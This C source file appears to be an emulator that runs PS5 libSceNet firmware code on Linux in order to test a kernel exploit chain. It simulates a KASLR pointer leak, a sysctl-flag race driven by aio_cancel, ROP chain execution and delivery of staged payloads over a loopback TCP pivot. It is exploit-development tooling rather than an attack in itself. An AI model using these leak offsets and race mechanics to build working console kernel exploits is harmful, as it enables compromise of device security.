/*
 * emu_scenet.c — Firmware-agnostic libSceNet process emulator
 *
 * Maps the real libSceNet SPRX at a fixed address and runs real SPRX
 * code (FreeChunk, timer_tick, build_request) natively on x86-64 Linux.
 * PLT/GOT entries are auto-detected from the ELF and patched to C stubs.
 *
 * Build:
 *   gcc -o emu_scenet tools/emu_scenet.c -Wall -O0 -g -Wno-format
 *
 * Usage:
 *   python3 tools/run_emu.py 2.00       # via wrapper (recommended)
 *   python3 tools/run_emu.py 4.51 -v
 *   python3 tools/run_emu.py 13.20
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <signal.h>
#include <setjmp.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <fcntl.h>
#include <errno.h>
#include <unistd.h>
#include <elf.h>
#include <time.h>
#include <pthread.h>
#include <arpa/inet.h>
#include <ucontext.h>

#define N_BASE       0x800000000ULL
#define LC_BASE      0x900000000ULL
#define LK_BASE      0xA00000000ULL
#define HEAP_BASE    0x300000000ULL
#define HEAP_SIZE    0x4000000

/* ═══════════════════════════════════════════════════════════════
 * Runtime offsets — loaded from command-line args (from offsets.py)
 * ═══════════════════════════════════════════════════════════════ */

static struct {
    uint32_t buf_recv, data_start, timer_mgr, session_head;
    uint32_t build_request, sendnotif, got_memset, got_close;
    uint32_t dispatcher, pool_start, pool_end;
    uint32_t plt_memcpy, plt_socketex, plt_bind, plt_listen, plt_accept;
    uint32_t plt_ioctl, plt_read, plt_usleep;
    uint32_t plt_pthread_create, plt_pthread_join, plt_pthread_mutex_unlock;
    uint32_t signal_eventloop, thread_exit, sync_signal, sync_obj_direct;
} OFF;

static struct {
    uint32_t socket, write, read, close, pipe2, getpid;
    uint32_t mmap, recvfrom, sendmsg, setsockopt, connect;
    uint32_t sysctlbyname, kernel_dlsym, clean_syscall;
} LK_OFF;

static uint64_t g_rtmsg2_ret_rva = 0;  /* KERNEL rtmsg2_ret offset (for KASLR simulation) */

/* Sysctl OID simulation: shadow state for the relapse race.
   Loaded from relapse offsets + kernel ELF at startup. */
static struct {
    uint32_t kindByte3_rva;   /* RVA of OID A kind byte 3 (race target) */
    uint32_t deadSink_rva;    /* RVA of OID A deadSink byte */
    uint32_t arg1Value_rva;   /* RVA of OID A's integer value */
    uint8_t  kind_byte3;      /* shadow of the kind byte (loaded from kernel) */
    uint8_t  deadSink_byte;   /* shadow of the deadSink byte (loaded from kernel) */
    int32_t  sysctl_value;    /* simulated kern.smp.cpus value */
    int      cancel_count;    /* how many aio_cancels have fired */
    int      enforce_secure;  /* check CTLFLAG_SECURE (2.xx behavior) */
} g_sysctl_sim = {0, 0, 0, 0x80, 0xFF, 16, 0, 0};

static int parse_offset(const char *arg) {
    char key[64];
    uint32_t val;
    if (sscanf(arg, "%63[^=]=0x%x", key, &val) != 2 &&
        sscanf(arg, "%63[^=]=%u", key, &val) != 2)
        return 0;
    #define TRY(f) if (strcmp(key, #f) == 0) { OFF.f = val; return 1; }
    TRY(buf_recv) TRY(data_start) TRY(timer_mgr) TRY(session_head)
    TRY(build_request) TRY(sendnotif) TRY(got_memset) TRY(got_close)
    TRY(dispatcher) TRY(pool_start) TRY(pool_end)
    TRY(plt_memcpy) TRY(plt_socketex) TRY(plt_bind) TRY(plt_listen) TRY(plt_accept)
    TRY(plt_ioctl) TRY(plt_read) TRY(plt_usleep)
    TRY(plt_pthread_create) TRY(plt_pthread_join) TRY(plt_pthread_mutex_unlock)
    TRY(signal_eventloop) TRY(thread_exit) TRY(sync_signal) TRY(sync_obj_direct)
    #undef TRY
    #define TRY_LK(f) if (strcmp(key, "lk_" #f) == 0) { LK_OFF.f = val; return 1; }
    TRY_LK(socket) TRY_LK(write) TRY_LK(read) TRY_LK(close)
    TRY_LK(pipe2) TRY_LK(getpid) TRY_LK(mmap) TRY_LK(recvfrom)
    TRY_LK(sendmsg) TRY_LK(setsockopt) TRY_LK(connect)
    TRY_LK(sysctlbyname) TRY_LK(kernel_dlsym) TRY_LK(clean_syscall)
    #undef TRY_LK
    if (strcmp(key, "rtmsg2_ret") == 0) { g_rtmsg2_ret_rva = val; return 1; }
    if (strcmp(key, "oid_a_kindByte3") == 0) { g_sysctl_sim.kindByte3_rva = val; return 1; }
    if (strcmp(key, "oid_a_deadSink") == 0) { g_sysctl_sim.deadSink_rva = val; return 1; }
    if (strcmp(key, "oid_a_arg1Value") == 0) { g_sysctl_sim.arg1Value_rva = val; return 1; }
    return 0;
}

/* ═══════════════════════════════════════════════════════════════
 * Global emulator state
 * ═══════════════════════════════════════════════════════════════ */

static uint8_t *g_base;
static size_t g_mapped_size;
static uint64_t g_heap_ptr;
static int g_verbose = 0;

#define MAX_CAPTURES 16
static struct { uint8_t data[2048]; size_t len; } g_captures[MAX_CAPTURES];
static int g_capture_count = 0;

static sigjmp_buf g_crash_jmp;
static volatile int g_crashed = 0;

/* ── Phase 4: LK syscall interception ──
 *
 * Two mechanisms:
 *   1. ud2 patch at clean_syscall's `syscall` (0F 05 → 0F 0B).  Every LK
 *      wrapper runs its real prologue/arg-setup code; only the kernel
 *      transition is intercepted via SIGILL.  The handler reads RAX
 *      (syscall number) and the argument registers the wrapper set up.
 *   2. int3 patches at N functions called directly (sendnotif, etc.)
 *      that can't run because they need session state.
 */
#define MAX_LK_BP 8
static struct {
    uint64_t addr;
    const char *name;
    uint8_t orig_byte;
} g_lk_bp[MAX_LK_BP];
static int g_lk_bp_count = 0;
static int g_phase4_calls = 0;
static int g_phase4_next_fd = 100;
static uint64_t g_sim_kernel_base = 0; /* randomized kernel base for KASLR simulation */

/* Error injection: fail the Nth syscall of a given type.
   Set via --fault=<syscall>:<n> (e.g. --fault=read:2 fails the 2nd read). */
static struct {
    int sysno;      /* PS5 syscall number to fault, or 0 = disabled */
    int call_nr;    /* fail on the Nth call (1-based) */
    int count;      /* running counter */
    int fired;      /* set when the fault was injected */
} g_fault = {0};
static int g_clobber_r8 = 0; /* --clobber-r8: validate R8 on sysctlbyname (PS5 2.xx behavior) */
static uint64_t g_last_r8 = 0; /* R8 value from the most recent syscall (for diagnostics) */
static int g_last_sysno = 0;
#define MAX_SYSCALL_PATCHES 512
static uint64_t g_syscall_addrs[MAX_SYSCALL_PATCHES];
static int g_syscall_patch_count = 0;

/* PS5 syscall numbers (extracted from LK wrapper `mov eax, <nr>`) */
#define PS5_SYS_READ       3
#define PS5_SYS_WRITE      4
#define PS5_SYS_CLOSE      6
#define PS5_SYS_GETPID     20
#define PS5_SYS_RECVFROM   30
#define PS5_SYS_RECVFROM_RAW 29  /* FreeBSD SYS_recvfrom, used by reload_loop */
#define PS5_SYS_SENDMSG    28
#define PS5_SYS_SOCKET     97
#define PS5_SYS_CONNECT    98
#define PS5_SYS_SETSOCKOPT 105
#define PS5_SYS_SOCKETPAIR 135
#define PS5_SYS_SYSCTL     202
#define PS5_SYS_SYSCTLBYNAME 570
#define PS5_SYS_MMAP       477
#define PS5_SYS_JITSHM     533
#define PS5_SYS_AIO_POLL   664
#define PS5_SYS_AIO_CANCEL 666
#define PS5_SYS_AIO_CMD    669
#define PS5_SYS_PIPE2      687

static void lk_bp_install_at(uint64_t addr, const char *name) {
    if (!addr || g_lk_bp_count >= MAX_LK_BP) return;
    uint8_t *p = (uint8_t *)addr;
    g_lk_bp[g_lk_bp_count].addr = addr;
    g_lk_bp[g_lk_bp_count].name = name;
    g_lk_bp[g_lk_bp_count].orig_byte = *p;
    *p = 0xCC;
    g_lk_bp_count++;
}

static void lk_phase4_install(void) {
    /* Scan entire LK code segment for `syscall` (0F 05) and replace with
       `ud2` (0F 0B).  Every LK wrapper runs its real prologue and argument
       setup; only the kernel transition is intercepted. */
    g_syscall_patch_count = 0;
    uint8_t *lk = (uint8_t *)LK_BASE;
    /* g_lk_code_end is set during load_sprx for LK — approximate with mapped size */
    size_t scan_len = 0x80000; /* 512KB covers any LK binary */
    for (size_t i = 0; i + 1 < scan_len && g_syscall_patch_count < MAX_SYSCALL_PATCHES; i++) {
        if (lk[i] == 0x0F && lk[i+1] == 0x05) {
            g_syscall_addrs[g_syscall_patch_count++] = LK_BASE + i;
            lk[i+1] = 0x0B; /* 0F 05 → 0F 0B (ud2) */
        }
    }
    if (g_verbose)
        printf("  Patched %d syscall→ud2 in LK\n", g_syscall_patch_count);
}

static void lk_phase4_restore(void) {
    for (int i = 0; i < g_syscall_patch_count; i++) {
        uint8_t *p = (uint8_t *)g_syscall_addrs[i];
        p[1] = 0x05; /* 0F 0B → 0F 05 (restore syscall) */
    }
    g_syscall_patch_count = 0;
    for (int i = 0; i < g_lk_bp_count; i++) {
        uint8_t *p = (uint8_t *)g_lk_bp[i].addr;
        *p = g_lk_bp[i].orig_byte;
    }
    g_lk_bp_count = 0;
}

static void phase4_sigill_handler(int sig, siginfo_t *si, void *ctx) {
    ucontext_t *uc = (ucontext_t *)ctx;
    uint64_t rip = uc->uc_mcontext.gregs[REG_RIP];

    /* ud2 at any patched syscall site: real LK wrapper executed, regs are set */
    if (rip >= LK_BASE && rip < LK_BASE + 0x80000) {
        g_phase4_calls++;
        uint64_t sysno = uc->uc_mcontext.gregs[REG_RAX];
        uint64_t rdi = uc->uc_mcontext.gregs[REG_RDI];
        uint64_t rsi = uc->uc_mcontext.gregs[REG_RSI];
        uint64_t rdx = uc->uc_mcontext.gregs[REG_RDX];
        uint64_t r10 = uc->uc_mcontext.gregs[REG_R10];
        uint64_t r8  = uc->uc_mcontext.gregs[REG_R8];
        uint64_t ret_val = 0;

        /* Error injection: if this syscall matches the fault config, return -1
           with CF=1 (error flag) on the configured call number. */
        if (g_fault.sysno && (int)sysno == g_fault.sysno) {
            g_fault.count++;
            if (g_fault.count == g_fault.call_nr) {
                g_fault.fired = 1;
                fprintf(stderr, "  [FAULT] injecting error on syscall %lu call #%d\n",
                        sysno, g_fault.count);
                uc->uc_mcontext.gregs[REG_RAX] = (uint64_t)-1;
                uc->uc_mcontext.gregs[REG_EFL] |= 1ULL; /* set CF = error */
                uc->uc_mcontext.gregs[REG_RIP] = rip + 2;
                return;
            }
        }

        /* For write/read/close: if the fd is a real open fd (from the
           live TCP accept()), do the real syscall so data actually flows
           over the wire.  Simulated fds (route socket etc.) fail the
           fcntl check and get the simulated return value. */
        int fd_is_real = ((int64_t)rdi >= 0 && fcntl((int)rdi, F_GETFD) >= 0);

        if (sysno == PS5_SYS_SOCKET) {
            ret_val = g_phase4_next_fd++;
            if (g_verbose)
                fprintf(stderr, "  [SYSCALL] socket(%lu,%lu,%lu) → fd %lu\n",
                        rdi, rsi, rdx, ret_val);
        } else if (sysno == PS5_SYS_WRITE) {
            if (fd_is_real) {
                ret_val = write((int)rdi, (void *)rsi, (size_t)rdx);
                if (g_verbose)
                    fprintf(stderr, "  [SYSCALL] write(fd=%lu, len=0x%lx) → %ld [real]\n",
                            rdi, rdx, (long)ret_val);
            } else {
                ret_val = rdx;
                if (g_verbose)
                    fprintf(stderr, "  [SYSCALL] write(fd=%lu, len=0x%lx) [sim]\n", rdi, rdx);
            }
        } else if (sysno == PS5_SYS_READ) {
            if (fd_is_real) {
                ret_val = read((int)rdi, (void *)rsi, (size_t)rdx);
                if (g_verbose)
                    fprintf(stderr, "  [SYSCALL] read(fd=%lu, len=0x%lx) → %ld [real]\n",
                            rdi, rdx, (long)ret_val);
            } else {
                ret_val = rdx;
                /* Populate RTM response with simulated KASLR leak data */
                if (rdx == 0x1EF && g_rtmsg2_ret_rva && rsi >= N_BASE) {
                    uint8_t *buf = (uint8_t *)rsi;
                    struct { uint16_t msglen; uint8_t version, type; } *hdr =
                        (void *)buf;
                    hdr->msglen = 0x1C8;
                    hdr->version = 5;
                    hdr->type = 4; /* RTM_GET */
                    /* Realistic sockaddr layout matching real HW (mask 0x47):
                       DST(0x10) + GATEWAY(0x10) + NETMASK(0x10) + AUTHOR(0xFF)
                       at offsets 0x98, 0xA8, 0xB8, 0xC8 */
                    *(int32_t *)(buf + 0x0C) = 0x47;
                    /* sockaddr_in6 stubs: sa_len=0x10 for DST/GW/NETMASK */
                    buf[0x98] = 0x10; buf[0x99] = 0x1C; /* AF_INET6 */
                    buf[0xA8] = 0x10; buf[0xA9] = 0x1C;
                    buf[0xB8] = 0x10; buf[0xB9] = 0x1C;
                    /* AUTHOR: sa_len=0xFF, place kernel pointer at +0xB8
                       (absolute offset 0xC8+0xB8 = 0x180, matching real HW) */
                    buf[0xC8] = 0xFF; buf[0xC9] = 0;
                    uint64_t fake_ret = g_sim_kernel_base + g_rtmsg2_ret_rva;
                    memcpy(buf + 0x180, &fake_ret, 8);
                    if (g_verbose)
                        fprintf(stderr, "  [SYSCALL] read(fd=%lu) → RTM with rtmsg2_ret=0x%lx (kbase=0x%lx)\n",
                                rdi, fake_ret, g_sim_kernel_base);
                } else if (g_verbose) {
                    fprintf(stderr, "  [SYSCALL] read(fd=%lu, len=0x%lx) [sim]\n", rdi, rdx);
                }
            }
        } else if (sysno == PS5_SYS_CLOSE) {
            if (fd_is_real) close((int)rdi);
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] close(%lu)%s\n",
                                   rdi, fd_is_real ? " [real]" : "");
        } else if (sysno == PS5_SYS_PIPE2) {
            int fd1 = g_phase4_next_fd++, fd2 = g_phase4_next_fd++;
            if (rdi >= N_BASE && rdi < N_BASE + g_mapped_size + 0x200000) {
                *(int32_t *)rdi = fd1;
                *(int32_t *)(rdi + 4) = fd2;
            }
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] pipe2() → %d,%d\n", fd1, fd2);
        } else if (sysno == PS5_SYS_MMAP) {
            ret_val = 0;
            if (g_verbose)
                fprintf(stderr, "  [SYSCALL] mmap(0x%lx, 0x%lx)\n", rdi, rsi);
        } else if (sysno == PS5_SYS_RECVFROM || sysno == PS5_SYS_RECVFROM_RAW) {
            if (fd_is_real) {
                /* Loop-read to handle non-blocking sockets: the chain's
                   ioctl(FIONBIO) targets the listen fd, not the accepted fd,
                   so the conn fd may still be non-blocking. */
                size_t total = 0, want = (size_t)rdx;
                uint8_t *dst = (uint8_t *)rsi;
                while (total < want) {
                    ssize_t n = recv((int)rdi, dst + total, want - total, 0);
                    if (n > 0) { total += n; continue; }
                    if (n == 0) break; /* EOF */
                    if (errno == EAGAIN || errno == EWOULDBLOCK) {
                        usleep(10000); continue;
                    }
                    break; /* real error */
                }
                ret_val = total > 0 ? (int64_t)total : -1;
                if (g_verbose)
                    fprintf(stderr, "  [SYSCALL] recvfrom(fd=%lu, len=0x%lx) → %ld [real]\n",
                            rdi, rdx, (long)ret_val);
            } else {
                ret_val = rdx;
                if (g_verbose)
                    fprintf(stderr, "  [SYSCALL] recvfrom(fd=%lu, len=0x%lx) [sim]\n", rdi, rdx);
            }
        } else if (sysno == PS5_SYS_SENDMSG) {
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] sendmsg(fd=%lu)\n", rdi);
        } else if (sysno == PS5_SYS_SETSOCKOPT) {
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] setsockopt(fd=%lu)\n", rdi);
        } else if (sysno == PS5_SYS_CONNECT) {
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] connect(fd=%lu)\n", rdi);
        } else if (sysno == PS5_SYS_SOCKETPAIR) {
            int fd1 = g_phase4_next_fd++, fd2 = g_phase4_next_fd++;
            if (r10 >= N_BASE && r10 < N_BASE + g_mapped_size + 0x200000) {
                *(int32_t *)r10 = fd1;
                *(int32_t *)(r10 + 4) = fd2;
            }
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] socketpair() → %d,%d\n", fd1, fd2);
        } else if (sysno == PS5_SYS_SYSCTL) {
            ret_val = 0;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] __sysctl()\n");
        } else if (sysno == PS5_SYS_SYSCTLBYNAME) {
            /* sysctlbyname(name, oldp, oldlenp, newp, newlen)
               → RDI=name, RSI=oldp, RDX=oldlenp, R10=newp, R8=newlen
               Kernel panics if newp==NULL && newlen!=0 on 2.xx. */
            if (g_clobber_r8 && r10 == 0 && r8 != 0) {
                g_crashed = 1;
                fprintf(stderr, "  [CRASH] sysctlbyname: newp=NULL but newlen=0x%lx "
                        "(stale R8 from syscall %d — would panic on PS5 2.xx)\n",
                        r8, g_last_sysno);
                siglongjmp(g_crash_jmp, SIGSEGV);
            }
            ret_val = 0;
            if (g_verbose)
                fprintf(stderr, "  [SYSCALL] sysctlbyname(oldp=0x%lx, newp=0x%lx, newlen=0x%lx)\n",
                        rsi, r10, r8);
        } else if (sysno == PS5_SYS_JITSHM) {
            ret_val = g_phase4_next_fd++;
            if (g_verbose) fprintf(stderr, "  [SYSCALL] jitshm_create() → %lu\n", ret_val);
        } else if (sysno == PS5_SYS_AIO_CMD || sysno == PS5_SYS_AIO_POLL ||
                   sysno == PS5_SYS_AIO_CANCEL) {
            ret_val = 0;
            if (sysno == PS5_SYS_AIO_CANCEL && g_sysctl_sim.kindByte3_rva) {
                g_sysctl_sim.cancel_count++;
                g_sysctl_sim.kind_byte3--;
                g_sysctl_sim.deadSink_byte--;
                if (g_verbose >= 2)
                    fprintf(stderr, "  [SYSCALL] aio_cancel() — sim: "
                            "kind_byte3=0x%02x deadSink=0x%02x (cancel #%d)\n",
                            g_sysctl_sim.kind_byte3, g_sysctl_sim.deadSink_byte,
                            g_sysctl_sim.cancel_count);
                else if (g_verbose)
                    fprintf(stderr, "  [SYSCALL] aio_cancel()\n");
            } else if (g_verbose) {
                fprintf(stderr, "  [SYSCALL] aio_%s()\n",
                    sysno == PS5_SYS_AIO_CMD ? "submit" :
                    sysno == PS5_SYS_AIO_POLL ? "poll" : "cancel");
            }
        } else {
            if (g_verbose)
                fprintf(stderr, "  [SYSCALL] unknown nr=%lu(0x%lx, 0x%lx, 0x%lx)\n",
                        sysno, rdi, rsi, rdx);
        }

        uc->uc_mcontext.gregs[REG_RAX] = ret_val;
        /* Clear carry flag (CF) to indicate success — LK wrappers check
           `jb error_handler` after syscall which branches on CF=1 */
        uc->uc_mcontext.gregs[REG_EFL] &= ~1ULL;
        g_last_sysno = (int)sysno;
        g_last_r8 = r8;
        /* Skip ud2 (2 bytes) → land on the instruction after `syscall` */
        uc->uc_mcontext.gregs[REG_RIP] = rip + 2;
        return;
    }

    /* Not our ud2 — treat as crash */
    g_crashed = 1;
    fprintf(stderr, "  [CRASH] SIGILL at 0x%lx\n", rip);
    siglongjmp(g_crash_jmp, sig);
}

static void phase4_sigtrap_handler(int sig, siginfo_t *si, void *ctx) {
    ucontext_t *uc = (ucontext_t *)ctx;
    uint64_t rip = uc->uc_mcontext.gregs[REG_RIP];
    /* int3 for N functions (sendnotif etc.) — RIP is one past 0xCC */
    for (int i = 0; i < g_lk_bp_count; i++) {
        if (g_lk_bp[i].addr == rip - 1) {
            g_phase4_calls++;
            uint64_t rdi = uc->uc_mcontext.gregs[REG_RDI];
            const char *name = g_lk_bp[i].name;
            if (g_verbose) {
                if (strcmp(name, "sendnotif") == 0 &&
                    rdi >= N_BASE && rdi < N_BASE + 0x200000) {
                    char msg[64] = {0};
                    strncpy(msg, (const char *)rdi, sizeof(msg) - 1);
                    fprintf(stderr, "  [N] sendnotif(\"%s\")\n", msg);
                } else {
                    fprintf(stderr, "  [N] %s(0x%lx)\n", name, rdi);
                }
            }
            int64_t bp_ret = 0;
            /* Sysctl simulation: if this is sysctlbyname, simulate
               read/write against the shadow OID kind byte. */
            if (strcmp(name, "sysctlbyname") == 0 && g_sysctl_sim.kindByte3_rva) {
                uint64_t rsi = uc->uc_mcontext.gregs[REG_RSI]; /* oldp */
                uint64_t rdx = uc->uc_mcontext.gregs[REG_RDX]; /* oldlenp */
                uint64_t rcx = uc->uc_mcontext.gregs[REG_RCX]; /* newp (R10 on entry) */
                uint64_t r8  = uc->uc_mcontext.gregs[REG_R8];  /* newlen */
                int is_write = (rcx != 0 && r8 >= 4);
                int is_read  = (rsi != 0 && rdx != 0);
                int writable = (g_sysctl_sim.kind_byte3 & 0x40) != 0;
                int secure   = (g_sysctl_sim.kind_byte3 & 0x08) != 0;

                if (is_write) {
                    if (!writable || (secure && g_sysctl_sim.enforce_secure)) {
                        bp_ret = -1;  /* EPERM */
                        uc->uc_mcontext.gregs[REG_EFL] |= 1ULL; /* CF=1 */
                        if (g_verbose)
                            fprintf(stderr, "  [SYSCTL] write DENIED (kind=0x%02x %s%s)\n",
                                g_sysctl_sim.kind_byte3,
                                writable ? "WR" : "RD",
                                secure ? "|SECURE" : "");
                    } else {
                        int32_t newval;
                        memcpy(&newval, (void *)rcx, 4);
                        g_sysctl_sim.sysctl_value = newval;
                        if (g_verbose)
                            fprintf(stderr, "  [SYSCTL] write OK: value=0x%x (kind=0x%02x)\n",
                                newval, g_sysctl_sim.kind_byte3);
                    }
                }
                if (is_read && bp_ret == 0) {
                    /* Write the current value to oldp */
                    if (rsi >= N_BASE && rsi < N_BASE + 0x800000) {
                        memcpy((void *)rsi, &g_sysctl_sim.sysctl_value, 4);
                        if (rdx >= N_BASE)
                            *(uint32_t *)rdx = 4;
                    }
                    if (g_verbose >= 2)
                        fprintf(stderr, "  [SYSCTL] read: value=0x%x\n",
                            g_sysctl_sim.sysctl_value);
                }
            }
            uc->uc_mcontext.gregs[REG_RAX] = bp_ret;
            uint64_t rsp = uc->uc_mcontext.gregs[REG_RSP];
            uc->uc_mcontext.gregs[REG_RIP] = *(uint64_t *)rsp;
            uc->uc_mcontext.gregs[REG_RSP] = rsp + 8;
            return;
        }
    }
    g_crashed = 1;
    fprintf(stderr, "  [CRASH] unexpected SIGTRAP at 0x%lx\n", rip);
    siglongjmp(g_crash_jmp, sig);
}

static void crash_handler(int sig, siginfo_t *si, void *ctx) {
    ucontext_t *uc = (ucontext_t *)ctx;
    uint64_t rip = uc->uc_mcontext.gregs[REG_RIP];
    uint64_t rsp = uc->uc_mcontext.gregs[REG_RSP];
    fprintf(stderr, "  [CRASH] signal=%d RIP=0x%lx fault=0x%lx",
            sig, rip, (uint64_t)si->si_addr);
    if (rip >= N_BASE && rip < N_BASE + g_mapped_size)
        fprintf(stderr, " (N+0x%lx)", rip - N_BASE);
    fprintf(stderr, "\n");
    if (rsp > 0x1000) {
        uint64_t ret = *(uint64_t *)rsp;
        if (ret >= N_BASE && ret < N_BASE + g_mapped_size)
            fprintf(stderr, "  [CRASH] [RSP]=N+0x%lx\n", ret - N_BASE);
    }
    g_crashed = 1;
    siglongjmp(g_crash_jmp, sig);
}

/* ═══════════════════════════════════════════════════════════════
 * Stub functions
 * ═══════════════════════════════════════════════════════════════ */

static int g_rop_phase = 0;
static int g_rop_call_count = 0;

static uint64_t stub_unknown(void) {
    void *ret = __builtin_return_address(0);
    uint64_t r = (uint64_t)ret;
    if (g_rop_phase) {
        g_rop_call_count++;
        if (r >= N_BASE && r < N_BASE + 0x400000)
            fprintf(stderr, "  [ROP] PLT call #%d from N+0x%lx\n", g_rop_call_count, r - N_BASE);
        else if (r >= LC_BASE && r < LC_BASE + 0x400000)
            fprintf(stderr, "  [ROP] ret to LC+0x%lx\n", r - LC_BASE);
        else if (r >= LK_BASE && r < LK_BASE + 0x400000)
            fprintf(stderr, "  [ROP] ret to LK+0x%lx\n", r - LK_BASE);
        else
            fprintf(stderr, "  [ROP] ret to 0x%lx\n", r);
        if (g_rop_call_count >= 8) {
            fprintf(stderr, "  [ROP] chain executing — %d PLT calls confirmed\n",
                    g_rop_call_count);
            g_crashed = 1;
            siglongjmp(g_crash_jmp, 99);
        }
    } else {
        if (r >= N_BASE && r < N_BASE + 0x200000)
            fprintf(stderr, "  [STUB_UNK] called from N+0x%lx\n", r - N_BASE);
    }
    return 0;
}

static int stub_sendto(int fd, void *buf, size_t len, int flags,
                       void *addr, int addrlen) {
    if (g_capture_count < MAX_CAPTURES && len < 2048) {
        memcpy(g_captures[g_capture_count].data, buf, len);
        g_captures[g_capture_count].len = len;
        g_capture_count++;
    }
    uint8_t *p = (uint8_t *)buf;
    if (len >= 4)
        fprintf(stderr, "    type=%d txid=%02x%02x%02x\n", p[0], p[1], p[2], p[3]);
    return (int)len;
}

static int stub_get_time(uint64_t *out) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    *out = (uint64_t)ts.tv_sec * 1000000ULL + ts.tv_nsec / 1000;
    return 0;
}

static uint64_t stub_get_time_ret(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000ULL + ts.tv_nsec / 1000;
}

static int stub_mutex_lock(void *m) { return 0; }
static int stub_mutex_unlock(void *m) { return 0; }
static int stub_condvar_wait(void *cv, void *m) { return 1; }
static int stub_condvar_timedwait(void *cv, void *m, int t) { return 1; }
static uint64_t stub_stack_canary(void) { return 0xDEADCAFE12345678ULL; }

static int stub_klog_printf(const char *fmt, ...) {
    if (g_verbose) {
        va_list ap; va_start(ap, fmt);
        fprintf(stderr, "  [KLOG] "); vfprintf(stderr, fmt, ap);
        va_end(ap);
    }
    return 0;
}

/* ═══════════════════════════════════════════════════════════════
 * Real socket stubs for Phase 3+4 live TCP pivot
 *
 * Called via PLT → GOT when g_live_tcp is set.  The ROP chain opens
 * a real TCP listener on port 9020; a helper thread connects and
 * delivers the KASLR leak chain through the actual socket.
 * ═══════════════════════════════════════════════════════════════ */
static int g_live_tcp = 0;

/* IMPORTANT: These stubs run with RSP pointing into the ROP chain data.
   No fprintf or other deep-stack calls — their stack frames would overwrite
   chain data (sockaddr, upcoming gadgets).  Keep stack usage minimal. */

static int64_t stub_real_socketex(uint64_t name, uint64_t domain,
                                   uint64_t type, uint64_t proto, uint64_t flags) {
    int fd = socket((int)domain, (int)type, (int)proto);
    if (g_rop_phase) g_rop_call_count++;
    return fd;
}

static int64_t stub_real_bind(int fd, struct sockaddr *addr, socklen_t len) {
    struct sockaddr_in sa_linux = {0};
    uint8_t *raw = (uint8_t *)addr;
    sa_linux.sin_family = raw[1];
    memcpy(&sa_linux.sin_port, raw + 2, 2);
    memcpy(&sa_linux.sin_addr, raw + 4, 4);
    int so_reuseaddr = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &so_reuseaddr, sizeof(so_reuseaddr));
    int r = bind(fd, (struct sockaddr *)&sa_linux, sizeof(sa_linux));
    if (g_rop_phase) g_rop_call_count++;
    return r;
}

static int64_t stub_real_listen(int fd, int backlog) {
    int r = listen(fd, backlog);
    if (g_rop_phase) g_rop_call_count++;
    return r;
}

static int64_t stub_real_accept(int fd, void *addr, void *addrlen) {
    int cfd = accept(fd, addr, addrlen);
    if (g_rop_phase) g_rop_call_count++;
    return cfd;
}

static int64_t stub_real_read(int fd, void *buf, size_t len) {
    ssize_t n = read(fd, buf, len);
    if (g_rop_phase) g_rop_call_count++;
    return n;
}

static int64_t stub_real_ioctl(int fd, unsigned long req, void *arg) {
    if (req == 0x8004667E) req = FIONBIO;
    int r = ioctl(fd, req, arg);
    if (g_rop_phase) g_rop_call_count++;
    return r;
}

static int64_t stub_real_usleep(uint64_t us) {
    if (us > 1000000) us = 100000;
    usleep((useconds_t)us);
    if (g_rop_phase) g_rop_call_count++;
    return 0;
}

/* Helper thread: connect to the pivot listener and drive the full protocol.
   Phase 1: Send KASLR chain → read RTM leak
   Phase 2: Send relapse bootstrap → read echo test (8B)
   Phase 3: Send stage_done chain → read "DONE" ack (4B)
   Each phase only runs if the corresponding .bin was loaded. */
struct tcp_helper_args {
    uint16_t port;
    uint8_t *kaslr;       size_t kaslr_len;
    uint8_t *bootstrap;   size_t bootstrap_len;
    uint8_t *stage_done;  size_t stage_done_len;
    uint64_t rtmsg2_ret_rva; /* for KASLR verification */
};

static void _tcp_send_all(int fd, const uint8_t *buf, size_t len) {
    size_t sent = 0;
    while (sent < len) {
        ssize_t n = write(fd, buf + sent, len - sent);
        if (n <= 0) break;
        sent += n;
    }
}

static void *tcp_helper_thread(void *arg) {
    struct tcp_helper_args *ha = (struct tcp_helper_args *)arg;
    usleep(200000);

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { perror("  [TCP-helper] socket"); return NULL; }

    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET;
    sa.sin_port = htons(ha->port);
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    int retries = 20;
    while (retries-- > 0) {
        if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0) break;
        usleep(100000);
    }
    if (retries < 0) {
        fprintf(stderr, "  [TCP-helper] connect failed\n");
        close(fd); return NULL;
    }

    if (g_verbose)
        fprintf(stderr, "  [TCP-helper] connected\n");

    /* Phase 1: KASLR chain delivery */
    if (ha->kaslr_len) {
        if (g_verbose)
            fprintf(stderr, "  [TCP-helper] sending KASLR chain (%zu bytes)\n", ha->kaslr_len);
        _tcp_send_all(fd, ha->kaslr, ha->kaslr_len);

        uint8_t leak_buf[2048];
        ssize_t leak_len = read(fd, leak_buf, sizeof(leak_buf));
        if (leak_len > 0) {
            if (g_verbose)
                fprintf(stderr, "  [TCP-helper] received %zd bytes of RTM leak\n", leak_len);
            /* Parse the KASLR leak — same logic as exploit.py */
            if (leak_len >= 0x1AF && ha->rtmsg2_ret_rva) {
                uint16_t msglen;
                memcpy(&msglen, leak_buf, 2);
                if (msglen > 0x98 + 0x58) {
                    uint64_t author_start = msglen - 0x98 - 0x58;
                    uint64_t leak_off = author_start + 0xa8;
                    if (leak_off + 8 <= (uint64_t)leak_len) {
                        uint64_t rtmsg2_ret;
                        memcpy(&rtmsg2_ret, leak_buf + leak_off, 8);
